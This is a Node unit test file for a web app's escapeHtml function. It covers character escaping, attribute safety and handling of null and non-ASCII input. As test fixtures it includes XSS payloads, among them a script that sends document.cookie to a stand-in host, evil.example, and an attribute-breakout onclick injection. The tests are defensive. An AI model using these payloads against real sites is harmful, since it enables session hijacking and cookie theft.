// Unit tests for web_app/html_utils.js (run with: node --test tests/web/)
import { test } from "node:test";
import assert from "node:assert/strict";
import { escapeHtml } from "../../web_app/html_utils.js";

test("escapes every HTML-significant character", () => {
  assert.equal(escapeHtml(`<img src=x onerror="alert('x')">&\``), "&lt;img src=x onerror=&quot;alert(&#39;x&#39;)&quot;&gt;&amp;&#96;");
});

test("neutralises a stored-XSS payload in a notes field", () => {
  const payload = "<script>fetch('https://evil.example/?c='+document.cookie)</script>";
  const html = `<span>${escapeHtml(payload)}</span>`;
  assert.ok(!html.includes("<script>"));
  assert.ok(html.startsWith("<span>&lt;script&gt;"));
});

test("is safe inside quoted attributes", () => {
  const id = `x" onclick="steal()`;
  assert.equal(`data-id="${escapeHtml(id)}"`, 'data-id="x&quot; onclick=&quot;steal()"');
});

test("renders null and undefined as empty and stringifies other values", () => {
  assert.equal(escapeHtml(null), "");
  assert.equal(escapeHtml(undefined), "");
  assert.equal(escapeHtml(0), "0");
  assert.equal(escapeHtml(12.5), "12.5");
  assert.equal(escapeHtml(false), "false");
});

test("leaves plain text, including non-ASCII, unchanged", () => {
  assert.equal(escapeHtml("Indian Oil, MG Road — ₹105.40/L"), "Indian Oil, MG Road — ₹105.40/L");
});

test("escapes already-escaped text again, so call it exactly once per value", () => {
  assert.equal(escapeHtml("&amp;"), "&amp;amp;");
});
